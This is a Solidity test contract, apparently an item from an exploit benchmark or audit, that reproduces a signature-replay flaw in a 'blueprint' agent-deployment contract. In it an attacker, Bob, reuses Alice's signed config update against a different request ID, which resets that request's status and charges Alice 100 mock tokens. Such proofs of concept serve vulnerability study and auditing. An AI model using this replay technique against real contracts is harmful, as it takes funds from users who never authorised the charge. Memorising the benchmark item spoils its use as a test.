// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L02_r2 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    uint256 private constant COST = 100e18;

    address private alice;
    address private bob = address(0xB0B);
    address private worker;

    bytes32 private projA = bytes32(uint256(1));
    bytes32 private projB = bytes32(uint256(2));
    bytes32 private reqA;
    bytes32 private reqB;

    function exploit() internal override {
        alice = vm.addr(ALICE_PK);
        worker = workerAddress;

        _setupPayments();
        _createAgents();

        bytes memory sig = _signUpdate(projA, "updatedConfig1");

        // Alice legitimately uses her signature on reqA.
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projA, reqA, "updatedConfig1", sig
        );

        // Snapshot victim after the legitimate update.
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 beforeBal = mockToken.balanceOf(alice);

        // Worker submits proof for reqB, making it GeneratedProof.
        vm.prank(worker);
        blueprint.submitProofOfDeployment(projB, reqB, "proof2");
        assertEq(_status(reqB), 5, "reqB not GeneratedProof");

        // Bob replays Alice's signature against a different requestID.
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projA, reqB, "updatedConfig1", sig
        );

        assertEq(_status(reqB), 2, "reqB status not reset to Pickup");
        assertEq(mockToken.balanceOf(alice), beforeBal - COST, "victim not charged");
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function _createAgents() private {
        vm.startPrank(alice);
        reqA = blueprint.createAgentWithToken(
            projA, "base64Proposal1", worker, "serverURL", address(mockToken)
        );
        reqB = blueprint.createAgentWithToken(
            projB, "base64Proposal2", worker, "serverURL", address(mockToken)
        );
        vm.stopPrank();
    }

    function _signUpdate(bytes32 pId, string memory config) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            pId, config, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _status(bytes32 requestID) private view returns (uint8 s) {
        (bool ok, bytes memory data) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status call failed");
        (s, ) = abi.decode(data, (uint8, address));
    }
}
